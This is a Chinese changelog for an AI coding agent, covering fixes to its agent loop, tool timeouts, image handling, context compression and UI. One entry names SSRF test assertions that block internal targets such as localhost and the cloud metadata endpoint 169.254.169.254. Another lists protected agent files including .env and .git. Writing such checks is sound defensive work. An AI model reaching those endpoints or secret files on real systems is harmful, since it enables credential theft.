- **修复**：在 run() 与 run_single() 两条压缩续行路径上增加守护条件——**任务树已全部完成（`completed ≥ total`** **且** **`total > 0`）时跳过强制续行**，让模型正确完成的收尾总结直接结束。任务树仍有未完成项（或为空、无法判定）时保留原有续行机会，防失忆误终止的语义不变（agent.rs）。

## [CLI/GUI 1.0.213] - 2026-09-03

### 修复聊天上传图片后大模型收不到图（多模态丢失）

- **问题**：在聊天输入框粘贴/选择图片后发送，模型回复"尚未看到任何图片"（如 `The user wants me to explain a picture, but I haven't seen any image yet.`），图片完全没有进入大模型上下文。
- **根因**（两条链路叠加）：
  1. **agent 未接收图片**（agent.rs / lib.rs）：`send_message` 把图片正确组装成多模态 user 消息存入会话历史 `state.current_messages`，但真正驱动推理的 `agent.run(effective_message)` 只接收**纯文本字符串**，图片从未进入 agent 的 `messages` 上下文。
  2. **OpenAI 兼容接口序列化图片格式错误**（provider.rs）：OpenAiProvider 直接 `json!(request.messages)` 序列化，而 `MessageContent::Blocks` 里图片块被序列化成 Anthropic 风格内建结构体（`{"type":"image","source":{"type":"base64",...}}`），OpenAI 兼容自定义多模态模型无法识别，图片仍被丢弃。
- **修复**：
  - `AgentLoop` 新增 `initial_images` 字段与 `set_initial_images()`；`run()`/`run_single()` 注入用户消息时，若携带图片则改用 `ChatMessage::user_multimodal` 将图片作为内容块写入上下文。
  - `send_message` 创建 agent 后，把本次发送的图片注入 agent（而非仅存会话历史）。
  - `OpenAiProvider` 新增 `openai_messages()`：序列化请求前，把含图片的用户消息改写为 OpenAI 规范的多模态数组 `[{"type":"text",...},{"type":"image_url","image_url":{"url":"data:<media_type>;base64,<data>"}}]`；其余消息（含 assistant 工具调用、tool 结果）保持 `ChatMessage` 完整序列化，不破坏工具调用链路。
  - 新增回归单测：验证图片序列化为 `image_url` data url、且 assistant 工具调用消息的 `tool_calls` 字段保留。

### 修复 MCP SSRF 单测的网络依赖（mcp.rs）

- **问题**：`cargo test --workspace` 中 5 个 MCP 相关单测失败（`test_mcp_http_client_new`、`test_mcp_client_from_http_config`、`test_mcp_http_client_with_headers`、`test_cancel_request_http_not_supported`、`test_validate_mcp_url_rejects_internal`）。断言 `validate_mcp_url("http://example.com/mcp").is_ok()` 返回 Err。
- **根因**：SSRF 校验 `is_internal_address(host, true)` 对域名 `example.com` 做**实时 DNS 解析**（executor.rs）。在离线/受控网络（如国内无法解析 `example.com`）环境下解析失败，触发"未知即拒绝"安全策略，把公网域名误判为内网，导致公网 URL 校验被拒。单测因此依赖外部 DNS，结果随网络环境漂移。
- **修复**：将测试中的外部 URL 由 `http://example.com/mcp` 改为公网 IP 字面量 `http://1.1.1.1/mcp`。IP 字面量无需 DNS 即可由 `ip_is_internal` 判定为公网，测试确定性增强；同时保留对 `localhost:3000`、`169.254.169.254`（云元数据端点）等内网地址的 SSRF 拦截断言，安全语义不变。

## [CLI/GUI 1.0.212] - 2026-09-03

### 修复保存文件时"格式化失败: program not found"，并让 JS/TS 自动格式化真正可用

- **问题**：编辑区开启自动格式化后，保存文件反复弹出黄色警告 `格式化失败: 运行 formatter 失败: program not found（文件已保存）`。实际文件已保存成功，但格式化被误报为失败；其中 JS/TS 属常见文件类型却始终无法格式化。
- **修复**（gui/src-tauri/src/lib.rs `format_file`）：
  1. 启动 formatter 前用 `resolve_command_path` 解析完整可执行路径（Windows 下 `npx` → `npx.cmd`，优先 `.cmd/.bat/.exe` 真实文件），不再 `Command::new("npx")` 直接查找而漏掉批处理；
  2. JS/TS 的 `npx prettier` 增加 `--yes`，避免 npx 首次交互式询问"是否安装 prettier"在非交互环境卡住/失败；
  3. 各类型（rustfmt / gofmt / python -m black / npx prettier）工具**确实未安装**时判为"格式化工具不可用"，优雅跳过本次格式化并保留 `program not found` 兜底，保存正常、不再弹黄色警告。
- **验证**：`cargo check -p cncoder-gui` 通过；用解析到的 `npx.cmd --yes prettier --parser babel` 对 JS 文件端到端格式化成功（stdout 输出正确格式化结果）。

## [CLI/GUI 1.0.208] - 2026-09-03

### 修复长耗时工具被"无正文墙钟"误杀，任务不再无故中断停止

- **问题**：会话中任务在反复执行长耗时打包命令（`npx electron-packager`，单次可阻塞 300s）时，run 级"无正文墙钟"（默认连续 600s 未输出正文即停止）把工具**同步阻塞执行的时间**也算进"无正文"窗口。模型正确地在推进任务（打包→读产物→再打包），只是期间没输出正文 Token，累积的 300s×N 工具时间凑满 600s 即被判定"卡死黑洞"硬停，`任务已自动停止：模型连续 600s 未输出实际内容（仅思考/工具调用）`，任务中途夭折、无法收尾。
- **根因**（agent.rs `run` 内无正文墙钟）：`last_wall_content_instant.elapsed()` 是纯墙钟，包含 `step_execute` 内被长耗时工具阻塞的全部时间。设计本意是检测"思考+换参数工具调用"死循环，但未区分"阻塞在长任务上"与"空转/病态循环"。
- **修复**：新增 `wall_tool_blocked` 累计器——对每次 `step_execute` 的同步执行耗时计时并累加，墙钟判定改为有效时间 = `elapsed - wall_tool_blocked`；当真正产出正文 Token（或模型恢复成功）时清零两者。这样：
  - 合法长任务（打包/编译/安装/长测试）的阻塞时间不再计入"无正文"窗口 → 不再误杀，任务可正常完成；
  - 纯思考、空转、病态工具循环的时间仍被如实统计 → 卡死黑洞兜底检测保留。

## [CLI/GUI 1.0.211] - 2026-09-03

### 端到端验证 1.0.210 的 Electron 打包指导：CnCoder 自主闭环成功

- **验证方式**：将 happy_balloon_quiz 的 `web/main.js` 重置为启动即失败的损坏态（`loadFile('app.asar/index.html')` + `NODE_ENV 未设置默认 development`），用 1.0.210 的 CnCoder CLI 以 `--permission-mode full-auto` 无头运行，任务为「打包为可运行 Windows 桌面应用并实际启动验证」。
- **运行结果**：40 迭代、约 11 分钟，`success=true`。模型在系统提示的「桌面/Electron 构建·打包·验证权威规则」引导下**完全自主**完成闭环，无任何人工干预：
  1. 列出结构 → 定位真实入口 `web/index.html`（未假设在根）；
  2. 修复 `NODE_ENV 默认 development` → 改用 `const isDev = !app.isPackaged`（杜绝打包 exe 误走开发分支）；
  3. 修复无效路径 `loadFile('app.asar/index.html')` → `loadFile(path.join(__dirname,'web/index.html'))`；
  4. 同步修复源码与打包副本混淆（web/main.js 与 build_stage/main.js）；
  5. 修改后重新打包生成最新产物；
  6. 实际启动 `开心打气球.exe` 并检查 stderr：无 `ERR_FILE_NOT_FOUND`/`Cannot find module`/`Error while loading`，进程 PID 存活稳定，判定通过。
- **结论**：CnCoder 已在指令层具备"最正确的打包指挥"能力，无需代改目标工程即可让 LLM 自主完成并自证产物可用。产物：`dist\开心打气球-win32-x64\开心打气球.exe`。

## [CLI/GUI 1.0.210] - 2026-09-03

### 「继续」向上回溯真实目标任务 + 工具超时失败给出具体原因与应对指引 + 聊天列表滚动抖动消除

#### 1. 「继续」不再被误认为新指令，避免反复折腾

- **问题**：会话中用户发「继续」并非新指令，而是要求继续完成当初的目标任务。旧实现仅在"对话近几轮出现过任务完成/总结"时打一条复核提示，一旦用户连发多个「继续」或目标提示被压缩/折叠，模型就会把历史里的 continue 当成新任务，在即将收尾时再次调度大量工具调用、反复总结，浪费大量 tokens。
- **修复**（agent.rs）：新增 `resolve_root_task_goal` 向上回溯——沿消息历史跳过连续的「继续」式短指令与系统注入提示，取最近一条带真实要求的用户指令作为目标；若历史为空再回退到会话使命（mission）记录的原始目标，最后回退到已捕获的 task_goal。新增 `continue_goal_directive` 生成复核提示，携带真实目标任务，并明确三条规则：目标确已完成 → 不再调用任何工具、只输出简洁最终总结并询问；目标未完成 → 只推进该目标本身；不确定要继续哪项/是否完成 → 直接向用户提问，禁止盲目反复调用工具。

#### 2. 工具失败给出具体原因 + 成功给出结果

- **排查**：核查今天 8:41 后会话（session_202609012055348030000）的全部 34 次工具失败事件——read_file / search_in_file / git_log / git_diff / edit_file 等已返回具体原因（文件不存在并附相似路径建议、拒绝访问 os error 5、非 git 仓库、old_str==new_str 等），`run_python` 的参数校验也已指出缺 `code` 字段。**真正的大头是 13 次** **`run_command`** **反复「命令超时」**——旧超时文案只报一句超时，未给出为何超时、该如何处理，导致模型只能原样重试、反复烧 token。
- **修复**（executor.rs）：把 4 处全局超时错误文案增强为"具体原因 + 分场景应对指引"——区分 长时间下载/编译/安装（pip install 编译 wheel、cargo build、npm install）、卡住等待交互输入、任务本身耗时长，并明确告知模型：确为长任务请用 `run_in_background=true` 转后台或增大 `timeout_ms`/`timeout_secs`，否则先排查是否在等输入或拆分为更小步骤，**不要原样重试**。覆盖：倒置 dispatch 的通用工具超时（`工具 'X' 执行超时（N秒）`，两处）、`run_command` 流式 120s 超时（保留已捕获的部分输出）、`run_python`/`run_javascript` 代码执行超时。成功结果仍经 `tool_result` 消息与 `ToolExecuted` 事件完整返回给 LLM 与 UI。

#### 3. 聊天列表滚动抖动消除

- 调整 ChatPanel 虚拟化懒加载：为 Virtuoso 增加 `increaseViewportBy={{ top: 600, bottom: 600 }}`，预渲染视口上下 600px 内的条目，让条目在滚入视口前完成挂载与高度测量，消除"滚到边缘才临时挂载 → 测量 → 布局跳动"导致的空白/闪烁/抖动。

## [CLI/GUI 1.0.206] - 2026-09-02

### run_command 派生 GUI/后台应用提前返回，修复"启动验证死循环 + 120s 假卡死"

- **问题**：happy_balloon_quiz 会话中任务已修复构建成功并给出 `## 任务完成！` 总结，但 Agent 按"构建后必须启动产物验证"规则尝试启动 Electron GUI 应用时，`run_command` 对每条 `cmd /C start ...app.exe` 都阻塞 120s 后超时失败（"命令超时（120s），已终止"），模型换 `start`/`Start-Process`/`cmd /k` 等方式反复重试，陷入无法收尾的无限循环，直到用户手工中断——这正是用户感知的"明明做完了却又莫名其妙继续"。
- **根因**（executor.rs `execute_run_command_streaming`）：工具只有在 **stdout 与 stderr 两个管道都读到 EOF** 才返回。当命令启动一个 GUI 应用/守护进程时，被派生的子进程**继承了输出管道的写端**，管道永远不会 EOF，导致工具白等满整个超时（120s）。对正常构建/测试命令不适用（直连子进程存活，会正常读到 EOF）。
- **修复**：在流式读取循环中新增周期性探测——直连子进程（如 `cmd /C`）已退出后，若在 2s 宽限期内管道仍未 EOF，判定为"命令已将执行移交/启动后台或 GUI 应用"，立即提前返回当前已捕获的输出（记录 debug 日志），不再阻塞到整体超时；正常结束的子进程仍走标准 EOF 路径，不受影响。
- **效果**：Agent 启动 GUI 应用约 2s 即返回成功，可用 `check_command`/进程探测确认已启动后正常收尾总结；消除连续 120s 假卡死、`已 N 秒未收到新事件，任务可能卡住了` 误报以及由此触发的启动验证死循环。
- 新增回归测试 `test_run_command_returns_early_on_detached_child` 覆盖该路径。

## [CLI/GUI 1.0.205] - 2026-09-02

### 续跑护栏：任务完成后再次"继续"不再从头重跑

- **问题**：happy_balloon_quiz 构建会话中，根任务已多次验证完成并给出完成总结后，用户发一个"继续"，模型把历史里的 continue 当作新指令，从头重新执行构建（main.js / package.json / 安装依赖 / 打包 / 验证），单轮产生 800+ 次冗余工具调用、多次失败，最终只能靠用户手工中断。
- **根因**：`run()` 每次收到用户消息都会以全新一轮启动，模型面对历史中的"继续"指令且无新需求时，倾向"继续干活"而非"先判断任务是否已完成"。
- **修复**（agent.rs）：新增续跑护栏——当用户消息是"纯继续"式短指令（「继续」「continue」「接着」「go on」等，且不含具体需求）且对话近几轮已出现过"任务完成"/完成总结时，在进入主循环前注入一条系统提示，要求模型先复核根任务是否确已完成：已完成则仅输出简洁完成总结、不再重复执行；有新的具体要求则按新需求执行。长消息或含具体内容的消息不受影响，仍按正常新任务处理。
- 同时排查确认本会话其余工具失败（apply_patch 参数别名、package.json 配置文件过度保护、run_python 命令误传）均已在 v1.0.204 修复。

## [CLI/GUI 1.0.204] - 2026-09-02

### 工具调用健壮性修复

- **apply_patch 参数别名兼容**：模型按 schema 别名（`path`/`old_str`/`new_str`/`file`）传参时，`apply_patch` 因 Rust 端仅识别 `file_path`/`old_content`/`new_content` 而报「参数验证失败」导致反复重试。已为 `PatchOperation` 各字段新增 serde `alias` 兼容，不再拦截合法调用。新增回归测试 `test_apply_patch_alias_compat`。
- **配置文件保护过度拦截（package.json/cargo.toml）**：原「配置文件保护」用 `ends_with` 匹配任意路径，误把用户项目里的 `package.json`/`cargo.toml`/`tauri.conf.json` 一并拦截，导致 happy_balloon_quiz 等真实项目构建时反复失败、Agent 卡死。已收缩为仅保护 Agent 自身配置文件（`.mcp.json`、`.cncoder/*`、`.claude/*`、`.git/*`、`.env`），不再拦截用户项目的普通清单文件。

### 多模态图片输入提示 + 图片上传按钮

- **非多模态模型图片提示**：发送带图片消息前先查询所选模型 `supports_images` 能力；若当前模型不支持图片输入，在聊天窗明确提示「已忽略图片，仅发送文字」，不再让图片被后端静默丢弃、用户误以为已发送。后端新增 `Router::supports_images()` 与 `model_supports_images` 命令。
- **输入框图片图标可上传**：原来点击图片图标只是聚焦输入框（点击无效），现改为打开文件选择框，选中图片后读为 Base64 加入待发送列表，与 Ctrl+V 粘贴复用同一逻辑；选择非图片文件会给出提示。
- **删除输入框工具栏冗余「回退」按钮**：输入栏最左侧的「回退到上一检查点」与聊天内容区每条用户消息左侧已有的「回退到本轮」功能重叠且触发完全相同，已删除该按钮及其确认弹窗/处理器/状态，避免误操作。

## [CLI/GUI 1.0.203] - 2026-09-02

### 工具调用失败自愈（run_python 命令误传回退）

- 根因：模型执行 shell 命令（git/pytest/cd/pip 等）时误把 `command` 参数传给了 `run_python` 工具，而该工具 schema 要求 `code` 为必填，导致参数验证被拦截后模型反复重试、任务卡住。
- 修复：`run_python` 的 `required` 由 `["code"]` 置空并新增 `command` 参数；executor 检测到「有 command 无 code」时自动转交 `run_command` 执行。同步强化工具描述，明确区分 Python 代码与 shell 命令。
- 新增回归测试 `test_run_python_command_fallback` 与 `test_run_python_missing_code` 覆盖该路径，7 项 run_python 测试全部通过。

### 上下文压缩后恢复提示文案优化

- 将「压缩后恢复阶段：强制继续执行未完工作」改为更清晰温和的「压缩后继续任务：跟随进度摘要继续执行，勿提前结束」，避免「强制」一词造成误解，同时保留任务目标与进度摘要注入逻辑。

## [CLI/GUI 1.0.202] - 2026-09-02

### 任务完成总结 实时显示只展示一部分且格式不正确修复

**问题**：正常任务执行完毕后的「完成总结」，向聊天窗实时推送时只显示总结的一部分，且 Markdown 格式错乱（粗体裸露、有序列表/短横线列表不识别）。但关掉重开会话后，从持久化消息重建的总结却完整、格式化正常可读性强。说明问题只出现在**实时流式渲染路径**，持久化内容本身完整无误。

**根因**（三层叠加，后端为主）：

1. **后端排空模式丢正文（主根因）**：任务收尾时 Agent 完成信号先于事件排空到达，`lib.rs` 排空模式仅对 `Done`/`Error`/`SessionStats` 构造完整数据，其余事件（含携带完整总结正文的 `InferenceComplete`）退化为空 `data` 转发；前端因 `inference_complete` content 为空直接丢弃该事件 → 实时渲染只能用 `try_send` 丢片的 token 累积，缺行且未格式化。而会话持久化保存的是完整事件，重开软件重建自然正常。
2. **前端覆盖判定误分封**：`appendEvents` 把 `<summary-start>` 正常完成总结与 `<interrupt-start>` 中断总结混为一谈，残留 token 存在时误保留缺片缓冲而非用权威完整正文覆盖。
3. **总结态判别跨批次失效**：`sawToolCall` 每 rAF 批次从 false 重置，总结正文流式时无法标记 `likelySummary`，被当普通正文以纯文本渲染。

**修复**：

- 后端（lib.rs）：事件数据构造提取为 `build_agent_event_data`，主事件循环与排空模式共用，任何阶段转发的 `InferenceComplete` 都携带完整正文，根治竞态丢正文。
- 前端（chatTransformers.ts）：`InferenceComplete` 到达时仅对 `<interrupt-start>` 中断总结保留残留 token 累积，其余一律用完整 content 覆盖补回丢片；`sawToolCall` 改为从历史显示项推断跨批次判稳；流式增量与重建路径同步修复。

**验证**：`gui` 前端测试 74 项全部通过，含 3 项新增回归（工具调用与总结跨批次、token 丢片覆盖、中断保留正文）。

另：移除思考过程流式期间的「前 N 段思考已折叠…」提示文案（保留整轮/段落折叠行为，仅去掉这段跳动提醒）。

## [CLI/GUI 1.0.201] - 2026-09-02

### 界面分隔线柔和化，降低深色界面割裂感

**问题**：界面上的分隔线（标题栏底边、状态栏顶边、底部面板标签栏、编辑器面包屑、任务进度条顶线、总结分隔线等）全部复用 `--border`（深色 `#4a4a4a` 偏亮），在深色界面下对比强烈，视觉上"横七竖八全是线"。

**修复**（[index.css](file:///e:/develop/cncoder/gui/src/index.css) + [tailwind.config.js](file:///e:/develop/cncoder/gui/tailwind.config.js) + [TitleBar.tsx](file:///e:/develop/cncoder/gui/src/components/TitleBar.tsx) + [StatusBar.tsx](file:///e:/develop/cncoder/gui/src/components/StatusBar.tsx) + [Layout.tsx](file:///e:/develop/cncoder/gui/src/components/Layout.tsx) + [Editor.tsx](file:///e:/develop/cncoder/gui/src/components/Editor.tsx) + [ChatPanel.tsx](file:///e:/develop/cncoder/gui/src/components/ChatPanel.tsx)）：

- 新增独立 `--divider` 语义色（深色 `#2a2a2a` / 浅色 `#c6ccd4` / 高对比 `#4a5066`），从 `--border` 中剥离"分隔线"职责
- 主界面骨线分隔线统一从 `border-border` 切换为 `border-divider`，让分隔线融入面板底色、若有似无
- 输入框 / 卡片 / 按钮的边框层次保持不变，仅柔和化区块间分隔线

## [CLI/GUI 1.0.200] - 2026-09-01

### 任务完成总结实时渲染格式错乱根因修复

**根因**：后端 Token 事件用 `try_send`（通道满时静默丢弃），而 `InferenceComplete.content` 是 `collect_stream` 完整收集的权威最终文本（阻塞 `send` 保证送达）。但前端 `appendEvents` 在 `hasPendingContent=true`（有 token 累积）时**跳过了 InferenceComplete.content**，导致被丢弃的 token 无法补回。实时渲染的总结因缺失换行/空格/缩进而 Markdown 解析失败——粗体标记裸露、有序列表不识别、短横线无空格不被识别为列表项。而重载后从持久化的 `InferenceComplete.content` 加载就正确。

**修复**（[chatTransformers.ts](file:///e:/develop/cncoder/gui/src/utils/chatTransformers.ts#L479-L518)）：InferenceComplete 到达时**始终用权威 content 覆盖 token 累积**，但区分手动中断场景（残留 token 是用户已看到的正文，不能被后端注入的中断总结替换）：

- 正常完成 / 无残留 token / 两者都以 summary 标签开头 / 都不以 summary 开头 → 覆盖（补回被丢弃的 token）
- 仅当**有残留 token** 且 InferenceComplete 以 `<summary-start>`/`<interrupt-start>` 开头、而 token 累积不以 summary 开头时 → 保留 token 累积（中断场景保护）
- 流式增量路径与重建路径（rebuildDisplayItemsFromEvents）同步修复

**验证**：242 项前端测试全部通过，含 4 项中断场景回归测试（有/无残留 token × summary/interrupt 标签）

## [CLI/GUI 1.0.199] - 2026-09-01

### 工具调用失败根因修复（源自 23:11 后真实会话排查）+ 聊天上滚抖动优化

**Bug — search_in_file 收到目录参数时报"拒绝访问 (os error 5)"**

- 真实会话中模型两次传入目录（项目根、ui/），工具直接 `read_to_string` 目录在 Windows 上必然失败且无指引（executor.rs）
- 修复：目录参数自动降级为递归搜索——遍历最多 200 个文本文件（扩展名白名单），跳过 node_modules/.git/**pycache** 等噪声目录，聚合输出匹配片段并标注来源文件；无命中时返回明确提示（executor.rs）

**Bug — git 工具在非 git 仓库时倾倒整页 usage 帮助文本（数千字符浪费上下文）**

- git_log/git_diff 在非仓库目录把 git 的完整 usage 输出原样返回给模型（executor.rs）
- 修复（举一反三，dispatcher 级拦截覆盖全部 13 个 git\_* 工具）：检测 "not a git repository"/"does not have any commits"/"bad revision" 特征串，转为一句明确中文提示 + 可操作建议（git init / 先提交 / 确认引用）（executor.rs）
- 新增 2 项回归测试：目录参数递归搜索（含噪声目录跳过）、非仓库友好错误（不含 usage、长度 < 300 字符）

**优化 — 聊天上滚查看历史时的抖动**

- Virtuoso 虚拟化列表向上滚动渲染未测量的旧消息时高度未定导致视觉抖动（ChatPanel.tsx）
- 优化：startIndex 减小（正在上滚加载更早消息）期间，顶部居中显示「正在加载历史聊天内容…」+ 旋转动态图标的胶囊占位提示（不拦截点击），渲染稳定 400ms 后淡出；组件卸载时清理防抖定时器（ChatPanel.tsx）

## [CLI/GUI 1.0.198] - 2026-09-01

### 任务完成总结分隔线消失修复（总结标志被后端误剥离）

**Bug — v1.0.160（8 月 23 日）起** **`strip_empty_link_refs`** **把合法配对的** **`<summary-start>`/`</summary-end>`** **一并剥离，会话重载后总结退化成普通消息**

- 该标志是前端识别「任务完成总结」的确定性依据——logo 分隔线、「任务完成」标题、总结卡片样式全部依赖它（ChatPanel.tsx 的 SummaryDivider）
- 后端修复：新增 `keep_first_tag()` 去重辅助，保留首个合法 `<summary-start>`/`</summary-end>` 配对（多余的重复标签与残缺变体仍剥离），历史持久化不再丢失标志（agent.rs）
- 前端兜底：`displayItemsFromMessages`（无事件流的消息重载路径）为「最后一条 user 之后有工具调用」的最后一条助手消息补注入 `<summary-start>`，与事件重建路径行为一致（chatTransformers.ts）
- 新增测试：后端标签保留/去重/残缺剥离（agent.rs）、前端注入/纯问答不注入/不重复注入（chatTransformers.test.ts）

## [CLI/GUI 1.0.197] - 2026-09-01

### 任务完成总结 Markdown 渲染修复（表格错乱根因）+ GUI 编译错误修复

**Bug —** **`preprocessMarkdown`** **的"补换行"规则把表格单元格拦腰截断，GFM 表格语法被打断导致整表渲染错乱**

- 表格行保护：新增 `isTableLine()` 判定（`|...|` 数据行 / `---` 对齐分隔行），表格行内的「中文1、」「中文2.」「中文- 」等黏连修复全部跳过，单元格内容不再被强行拆行（summary.ts）
- 代码围栏感知：`preprocessMarkdown` 按 \`\`\` 围栏切分，围栏内的中文序号/黏连列表项原样保留，不再被"修复"破坏代码内容（summary.ts）
- 孤立编号合并保护：行首孤立编号与下一行合并时，下一行若为表格行（`|` 开头）则不合并（summary.ts）
- 新增 5 个回归测试：表格行保护 ×2、围栏保护、表格外黏连仍修复、隔离验证（summary.test.ts，全套 239 测试通过）

**Bug — v1.0.193 遗留的两个 release 编译错误（阻塞 GUI 打包）**

- E0277：全局 `EMAIL_NOTIFIER` 从 `std::sync::Mutex` 改为 `tokio::sync::Mutex`，`notify_task_completed` / `notify_task_failed` 锁获取改为 `.lock().await`，消除 `MutexGuard` 跨 await 持有导致的非 Send（notify_email.rs、agent.rs）
- E0599：`compress_context` 中 tauri `JoinHandle` 改用 `h.inner().is_finished()` 检测运行状态（lib.rs）

## [CLI/GUI 1.0.195] - 2026-09-01

### 压缩机制优化（session 摘要容量、microcompact 覆盖率、请求体上限）

**改进 — session 摘要保留更多内容，减少多层压缩后的信息丢失**

- `session_summary` 上限：2000 → 3500 字符（原 2000 对 5 次合并后信息密度过高）
- `session_summary_threshold`：3 → 5（减少 session 层压缩频率，保留更多 turn 级细节）
- `microcompact` 跳过阈值：2000 → 1000 字符（覆盖中等长度工具输出，如 grep_search 返回几百行代码片段）
- `compact_with_llm` 请求体上限：200K → 100K 字符（防止大会话压缩调用本身超限导致失败）
- `MAX_FULL_FILE_READS`：5 → 10（大型项目需保留更多文件读取元信息）
- `generate_summary` 添加 JSON 解析 fallback：参数解析失败时从原始字符串提取路径（用 `/` 或 `\` 检测）

## [CLI/GUI 1.0.194] - 2026-09-01

### 1:10 后聊天上下文工具调用持续失败根因修复（可恢复错误误触发"连续失败"硬停止）

**Bug — 同一批次内多个可恢复参数错误把** **`consecutive_tool_failures`** **灌满，硬停止打断批次并孤儿化剩余工具调用**

会话 `session_202609010108418610000`（GUI，01:10 起）实测：迭代 0 模型在同一批调用里发出 8 个 `todo_write`（参数格式错误，缺 `todos` 数组，顶层直接被塞了 `content/status/priority` 等）加 `list_directory`×2、`search_files`。工具执行返回 `InvalidArguments`（`"todos" is a required property`），但代码**无条件** `consecutive_tool_failures += 1`，5 次即达 `MAX_CONSECUTIVE_TOOL_FAILURES=5`，在 [agent.rs 并行路径](file:///E:/develop/cncoder/crates/cncoder-core/src/agent.rs#L12732) 触发硬 `break`（发 Error 事件"连续 5 次工具执行失败，已自动停止推理…"），本批次剩余 6 个 `tool_calls` 没有结果，被全局修复机制灌成 `[工具调用未完成：未收到有效的工具执行结果]` 占位。此后模型陷入"明明反复调工具却永远拿不到结果"的死循环，既有可恢复错误又与占位混在一起，会话彻底瘫痪。

根因：`ToolErrorClass::is_recoverable()` （参数无效/文件不存在/工具不存在/瞬时错误）在设计上"由模型下一轮自我纠正、不记录断路器失败"，但 E2 连续失败计数却在**所有**失败分支无条件累加，二者自相矛盾——把本该自愈的可恢复错误当成致命连续失败。

修复（agent.rs 全部 6 处 `consecutive_tool_failures += 1`）：

- 仅当 `!error_class.is_recoverable()`（串行/并行 Ok=false 分支）或 `!recoverable`（Err 分支）时才递增连续失败计数；可恢复错误不再计入硬停止阈值，让错误作为 tool_result 反馈给模型自行纠正，批次内其余有效工具（如 `list_directory`/`search_files`）正常执行、成功后计数归零
- 覆盖两套执行路径（并行工具路径、串行工具路径 + 另一 runner 的串行/并行两分支），保持行为一致

效果：同一批次内多个可恢复参数错误不再把会话打挂；模型能读到真实工具结果并自愈继续任务。（真实网络/持久错误仍由断路器与连续失败阈值守护，避免 token 浪费）

## [CLI/GUI 1.0.193] - 2026-09-01

### /model 切换模型后 AgentLoop 仍绑定旧提供商导致工具调用持续失败（HTTP 431）

**Bug — 切换模型后推理仍打到旧提供商（账号已封禁）**

用户在 CLI 执行 `/model agnes-2.5-flash` 切换到 Agnes 后，`route_info` 正确显示"提供商: Agnes，模型: agnes-2.5-flash"，但真正的推理请求仍打到旧默认提供商 SCNet（账号已被封禁），持续返回 `HTTP 431 Account Suspension`，导致 AgentLoop 所有迭代（含工具调用）全部失败。

根因：`try_create_agent_loop_with_reason` 用 `router.default_provider_name()` 决定绑定哪个 provider，**始终绑定固定默认提供商，完全忽略** **`/model`** **设置的用户模型覆盖**。于是 AgentLoop 的 ArrowLoop 请求走的是旧 provider 的 base_url，而 `route_info` 却显示新提供商，二者脱节。

修复（router.rs、main.rs）：

- 新增 `ModelRouter::resolve_agent_provider_name()`：优先返回"提供用户覆盖模型的提供商"（复用 `find_provider_for_model`，含非冷却期优先），否则才回退到默认提供商
- `try_create_agent_loop_with_reason` 改用该方法选择绑定 AgentLoop 的提供商，确保 `/model` 切换后引擎真正请求新提供商

## [CLI/GUI 1.0.192] - 2026-09-01

### 跨轮"失忆"修复（任务规划丢失）+ 工具失败信息透传闭合 + CLI temperature 精度 400

**Bug 1 — 上一轮 P0/P1/P2 规划在上下文折叠时被整体丢弃（"失忆"）**

`snip_compact_if_needed` 的折叠分支在中间消息过多时，会把 middle 区整体替换为"仅含消息计数"的纯摘要，用户上一轮下达的根任务（"给出界面提升方案"）与助手的 P0→P1→P2 实施规划被一并丢失，导致下一轮模型"忘了任务"、反复提示"没有找到 P0/P1 任务记录"。

修复（context.rs）：

- 折叠前收藏任务连续性关键信息：最早/最近的用户指令、最早/最近的助手陈述（方案规划通常承载在最早助手陈述中）
- 折叠摘要末尾追加四个区块：`[规划/方案]`、`[根任务]`、`[最近进展]`、`[最近用户指令]`，各区块上限 900 字符（`COLLAPSE_KEEP_TEXT_CAP`）
- 清理已不再引用的 `PRUNE_MINIMUM_SAVED_CHARS` 常量及遗留文档注释

**Bug 2 — 工具调用失败详情被泛化为"执行失败"（不可诊断）**

多处 `ToolCallFinished` 直接把 error_message 写死为字符串 `"执行失败"`，无论工具为何失败，Agent 都只拿到一句空泛提示，无法据此纠正路径/参数，导致 edit_file 等工具反复失败。

修复（agent.rs）：

- 工具不存在分支：`error_message = "工具不存在: {name}"`（原来错误写"执行失败"）
- 并行/串行工具调用 Err 分支：透传真实 `err_msg`（截断 200 字符）
- 断路器 Open 分支：透传给具体 `error_msg`，不再写死"执行失败"

**Bug 3 — edit_file 读不到文件时不提示候选路径（路径臆造反复失败）**

edit_file 文件不存在时只报"读取文件失败"，模型因不知真实目录不断臆造路径（如 `public/exam/*` 实际在 `src/Views/front/*`）。

修复（executor.rs）：文件不存在（NotFound）时复用 `find_similar_files_deep` 给出同 basename 候选路径，并提示先用 list_directory/glob 查看真实结构。

**Bug 4 — CLI 切换模型后 temperature 触发 HTTP 400（限制小数点2位）**

切换模型/提供商后，temperature 序列化时 f32 经转换产生浮点噪声（如 0.2 → 0.2000000029802322），CLI 一调用即 `HTTP 400 Bad Request: temperature 参数非法，限制小数点[2]位`。

修复（provider.rs）：新增 `round_temperature(t)` 将温度统一四舍五入保留 2 位小数，覆盖所有 provider 的 temperature 序列化点（OpenAI 兼容、Anthropic、Bedrock、AWS）。

## [CLI/GUI 1.0.191] - 2026-09-01

### ToolCallFinished 事件缺失 error_message 导致失败不可诊断 + API Key 编辑留空保存失败

**Bug 1 — ToolCallFinished 无错误信息（observability 缺失）**

`AgentStreamEvent::ToolCallFinished` 结构体只有 `call_id / tool_name / success / duration_ms` 四个字段，**没有 error_message**。所有工具调用失败（无论是 schema 拒绝、executor 执行错误还是外层 Result::Err），session 日志里都看不到失败原因——这是之前无法诊断 edit_file/multi_edit 等工具 dur=0ms 失败的根本原因。

修复：

- ToolCallFinished 新增 `error_message: Option<String>` 字段
- Ok 分支：success=false 时填入 `exec_result.error`
- Err 分支：填入格式化的错误字符串
- GUI lib.rs JSON 构造也同步输出 error_message
- 所有 Rust pattern matching 处加 `..` 忽略新增字段

**Bug 2 — 编辑提供商时 API Key 留空保存失败**

编辑已有提供商时，用户留空 API Key（placeholder 提示"留空则保留原有 API Key"），前端 saveProviderDialog 先调用 test_connection 传入空字符串 apiKey → 连接测试失败 → catch 住整个保存流程报错。

修复：编辑模式 + api_key 为空 + 该提供商需要 API Key（非本地模型）时，跳过 test_connection，直接调用 save_provider（后端已正确处理 api_key=None 时保留原有值）。

---

## [CLI/GUI 1.0.190] - 2026-09-01

### 系统性修复 Schema required+alias 不匹配 + http_request 放行 localhost

全量扫描 90 个工具 Schema，发现 8 处系统性问题：Schema `required` 强制主字段名存在，但同时定义了别名字段。JSON Schema 的 `required` 关键字只做字段名精确匹配，不理解别名语义，导致模型只传别名时被 schema 校验层 dur=0ms 拒绝。

